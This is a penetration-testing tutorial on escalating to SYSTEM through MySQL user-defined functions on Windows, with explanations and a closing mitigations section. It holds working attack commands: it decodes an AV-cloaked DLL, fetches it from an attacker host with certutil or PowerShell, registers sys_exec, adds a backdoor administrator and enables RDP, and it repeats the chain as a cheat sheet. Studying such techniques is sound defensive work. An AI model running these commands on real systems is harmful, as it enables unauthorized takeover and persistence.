# MySQL UDF Privilege Escalation (Windows)

## The Core Idea

MySQL supports **User-Defined Functions (UDFs)** — custom functions written in
C/C++, compiled as a shared library (`.dll` on Windows, `.so` on Linux), and
loaded into the MySQL server at runtime. Once loaded, these functions execute
**inside the `mysqld.exe` process**, with no privilege separation from the
server itself.

If MySQL runs as `NT AUTHORITY\SYSTEM` (a common Windows misconfiguration) and
you can:

1. write a DLL into MySQL's plugin directory, and
2. execute SQL as any user with the `INSERT` privilege on `mysql.*`

…then you can load a DLL that executes arbitrary OS commands as SYSTEM.

---

## Prerequisites Checklist

- [ ] MySQL is running (check with `Get-Process mysql*` or `netstat -ano`)
- [ ] MySQL service account is SYSTEM or high-privilege (check with `sc qc MySQL`)
- [ ] You have MySQL credentials (root or any user with `INSERT` on `mysql.*`)
- [ ] You have write access on the plugin directory (check with `icacls`)

---

## Step 1 — Confirm MySQL Is Running and Its Privilege Level

```powershell
# See running processes
Get-Process | Where-Object {$_.Name -like "mysql*"}

# Check the service configuration — look for "SYSTEM" under "SERVICE_START_NAME"
sc qc MySQL
```

If `SERVICE_START_NAME` is `LocalSystem`, MySQL runs as SYSTEM. That's the
jackpot.

---

## Step 2 — Find the Plugin Directory

MySQL loads UDF DLLs from its `plugin_dir`. Find it by querying MySQL:

```batch
mysql -u root -p -e "SHOW VARIABLES LIKE 'plugin_dir';"
```

Typical output on Windows:

```
+---------------+--------------------------+
| Variable_name | Value                    |
+---------------+--------------------------+
| plugin_dir    | C:\MySQL\lib\plugin\     |
+---------------+--------------------------+
```

---

## Step 3 — Check Write Access on the Plugin Directory

### What is `icacls`?

`icacls` (Integrity Control Access Control Lists) is the Windows CLI tool for
reading and modifying **Access Control Lists (ACLs)** on filesystem objects.

### What is a Windows ACL?

Every file, directory, registry key, and process on Windows has a **Security
Descriptor** containing:

- **DACL (Discretionary Access Control List)** — a list of ACEs (Access Control
  Entries) that say which principals (users/groups) can do what. This is what
  controls "who can read/write/execute this object."
- **SACL (System Access Control List)** — auditing rules (what gets written to
  the Security Event Log). Only admins with `SeSecurityPrivilege` can touch this.

When a process tries to access an object, Windows:
1. Looks at the process's **token** (contains the user's SID + all group SIDs).
2. Walks the DACL **top to bottom**.
3. Stops at the first ACE that matches a SID in the token and covers the
   requested access — granting or denying it.
4. If nothing matches → **implicit deny** (access refused).

Explicit DENY ACEs are placed before ALLOW ACEs by convention, so a deny always
wins over a lower allow for the same principal.

### Reading `icacls` output

```batch
icacls "C:\MySQL\lib\plugin"
```

Example output:

```
C:\MySQL\lib\plugin  BUILTIN\Administrators:(OI)(CI)(F)
                     NT AUTHORITY\SYSTEM:(OI)(CI)(F)
                     BUILTIN\Users:(OI)(CI)(M)
```

Permission flags:

| Flag   | Meaning |
|--------|---------|
| `F`    | Full control |
| `M`    | Modify — read, write, delete, execute (but not change permissions) |
| `RX`   | Read & execute |
| `R`    | Read only |
| `W`    | Write only |
| `(OI)` | Object Inherit — new **files** inside inherit this ACE |
| `(CI)` | Container Inherit — new **subdirectories** inside inherit this ACE |
| `(I)`  | This ACE was inherited from a parent object |

**The misconfiguration:** `BUILTIN\Users:(OI)(CI)(M)` means every authenticated
user — including a low-privilege account — can create and overwrite files in the
plugin directory, including DLLs.

The correct ACL should give only the MySQL service account read+execute, and
only Administrators full control:

```batch
# Remove Users from the ACL entirely
icacls "C:\MySQL\lib\plugin" /remove "BUILTIN\Users" /t

# Grant MySQL service account only read+execute
icacls "C:\MySQL\lib\plugin" /grant "NT SERVICE\MySQL:(OI)(CI)(RX)" /t
```

---

## Step 4 — Prepare the UDF DLL

### What is a UDF DLL, technically?

A UDF DLL is a standard Windows DLL that exports symbols with specific names
matching what MySQL's plugin loader expects:

```c
// MySQL calls this once to initialize the function (optional)
my_bool sys_exec_init(UDF_INIT *initid, UDF_ARGS *args, char *message);

// MySQL calls this for every invocation of sys_exec()
long long sys_exec(UDF_INIT *initid, UDF_ARGS *args,
                   char *is_null, char *error);

// MySQL calls this once at the end to free resources (optional)
void sys_exec_deinit(UDF_INIT *initid);
```

MySQL finds these using `GetProcAddress()` after loading the DLL via
`LoadLibrary()`. Because the DLL runs **inside** `mysqld.exe`, it inherits the
process's security context — SYSTEM, in our case.

### The DLL we use: `lib_mysqludf_sys`

This is an open-source UDF library specifically built for system interaction.
It exports two useful functions:

- **`sys_exec(command)`** — runs a shell command, returns the exit code
  (integer). Good for fire-and-forget commands (add a user, copy a file).
- **`sys_eval(command)`** — runs a command and returns its **stdout as a
  string**. More useful when you need output back inside a SQL query.

### Getting the DLL

SQLMap ships with this DLL in a "cloaked" (XOR-obfuscated) form to bypass AV.
Decode it with SQLMap's `cloak.py`:

```bash
python3 /opt/sqlmap/extra/cloak/cloak.py -d \
  -i /opt/sqlmap/data/udf/mysql/windows/64/lib_mysqludf_sys.dll_ \
  -o lib_mysqludf_sys_64.dll
```

- `-d` — decode
- `-i` — input (the `.dll_` cloaked file)
- `-o` — output (the real DLL)

**Architecture must match the server process.** MySQL on 64-bit Windows runs as
a 64-bit process. Loading a 32-bit DLL into a 64-bit process fails with
`ERROR_BAD_EXE_FORMAT` (`LoadLibrary` returns NULL). Always use:

- `windows/64/` for 64-bit MySQL (most modern Windows servers)
- `windows/32/` for 32-bit MySQL

---

## Step 5 — Transfer the DLL to the Target

Serve it from your attack machine:

```bash
python3 -m http.server 80
```

Download it on the target using `certutil`:

```batch
certutil -urlcache -split -f http://<ATTACKER_IP>/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
```

### Why `certutil`?

`certutil.exe` is a built-in Windows binary originally for certificate
management. The `-urlcache -split -f` flags repurpose it as a file downloader.
Because it's a signed Microsoft binary it's trusted by the OS and historically
ignored by AV — a classic **living-off-the-land (LotL)** technique. Modern EDR
does detect it, but it works on unmonitored targets.

Alternative transfer methods:

```powershell
# PowerShell
Invoke-WebRequest -Uri http://<ATTACKER_IP>/lib_mysqludf_sys_64.dll -OutFile C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll

# curl (available on Windows 10+)
curl http://<ATTACKER_IP>/lib_mysqludf_sys_64.dll -o C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll

# bitsadmin (older systems)
bitsadmin /transfer job /download /priority normal http://<ATTACKER_IP>/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll
```

---

## Step 6 — Register the UDF

```batch
mysql -u root -p"<PASSWORD>" -e "CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys_64.dll';"
```

### What happens under the hood

1. **MySQL reads `SONAME 'lib_mysqludf_sys_64.dll'`** and resolves the full
   path by prepending `plugin_dir` → `C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll`.

2. **MySQL calls `LoadLibrary(full_path)`** — the Windows API that maps the DLL
   into `mysqld.exe`'s virtual address space and runs its `DllMain` entry point.
   Since `mysqld.exe` is SYSTEM, this DLL is now loaded inside a SYSTEM process.

3. **MySQL calls `GetProcAddress(hModule, "sys_exec")`** to find the exported
   symbol in the loaded DLL. If the symbol isn't found, `CREATE FUNCTION` fails
   with "can't find symbol".

4. **MySQL inserts a row into `mysql.func`** — the system table that persists
   UDF registrations across server restarts. The row contains the function name,
   return type, and DLL filename.

5. From now on, `SELECT sys_exec(...)` dispatches directly to the C function
   inside the DLL.

Verify the registration:

```sql
SELECT * FROM mysql.func;
```

Remove the UDF when done:

```sql
DROP FUNCTION sys_exec;
```

This removes the `mysql.func` row. The DLL file on disk is not deleted
automatically — remove it manually to clean up.

---

## Step 7 — Execute Commands as SYSTEM

```batch
mysql -u root -p"<PASSWORD>" -e "SELECT sys_exec('whoami > C:\\Windows\\Temp\\out.txt');"
type C:\Windows\Temp\out.txt
```

Expected output: `nt authority\system`

For output directly in the SQL result (no temp file), use `sys_eval`:

```batch
mysql -u root -p"<PASSWORD>" -e "SELECT sys_eval('whoami');"
```

Common post-exploitation commands:

```sql
-- Read a file directly
SELECT sys_eval('type C:\\Users\\Administrator\\Desktop\\root.txt');

-- Add a backdoor local admin
SELECT sys_exec('net user hacker P@ssw0rd123! /add');
SELECT sys_exec('net localgroup administrators hacker /add');

-- Enable RDP
SELECT sys_exec('reg add "HKLM\\SYSTEM\\CurrentControlSet\\Control\\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f');
```

---

## Why This Attack Works — The Two Conditions

The attack requires **both** of these simultaneously:

| Condition | Why it matters |
|-----------|----------------|
| Write access on `plugin_dir` | Lets you plant the DLL |
| Ability to run `CREATE FUNCTION` SQL | Lets you load the DLL into the server |

Remove either one and the attack fails:

- No write access → can't drop the DLL → `CREATE FUNCTION` fails (file not found).
- Can't run `CREATE FUNCTION` → the DLL sits on disk harmlessly.

This is also why least-privilege SQL accounts matter: a read-only DB user cannot
register UDFs even if the plugin dir is world-writable.

---

## Defensive Mitigations

**Run MySQL as a least-privilege service account**, not SYSTEM. Even if UDF
exploitation succeeds, the attacker only gains the service account's privileges:

```
Services → MySQL → Properties → Log On → This account → NT SERVICE\MySQL
```

**Lock down the plugin directory ACL.** Only the MySQL service account needs
read+execute. No regular user should have write access.

**Disable UDF loading** if not needed. In `my.ini` / `my.cnf`:

```ini
[mysqld]
allow-suspicious-udfs = OFF
```

**Restrict `mysql.func` access.** Only root should have `INSERT` on `mysql.*`.

**Monitor for `CREATE FUNCTION ... SONAME`** in query logs — this is rarely
legitimate in production and almost always suspicious.

---

## Quick Reference

```bash
# 1. Confirm MySQL runs as SYSTEM
sc qc MySQL | findstr START_NAME

# 2. Get plugin_dir
mysql -u root -p -e "SHOW VARIABLES LIKE 'plugin_dir';"

# 3. Check ACL
icacls "C:\MySQL\lib\plugin"

# 4. Decode the DLL
python3 /opt/sqlmap/extra/cloak/cloak.py -d \
  -i /opt/sqlmap/data/udf/mysql/windows/64/lib_mysqludf_sys.dll_ \
  -o lib_mysqludf_sys_64.dll

# 5. Transfer
certutil -urlcache -split -f http://<IP>/lib_mysqludf_sys_64.dll C:\MySQL\lib\plugin\lib_mysqludf_sys_64.dll

# 6. Register
mysql -u root -p"<PASS>" -e "CREATE FUNCTION sys_exec RETURNS INTEGER SONAME 'lib_mysqludf_sys_64.dll';"

# 7. Execute
mysql -u root -p"<PASS>" -e "SELECT sys_eval('whoami');"
```
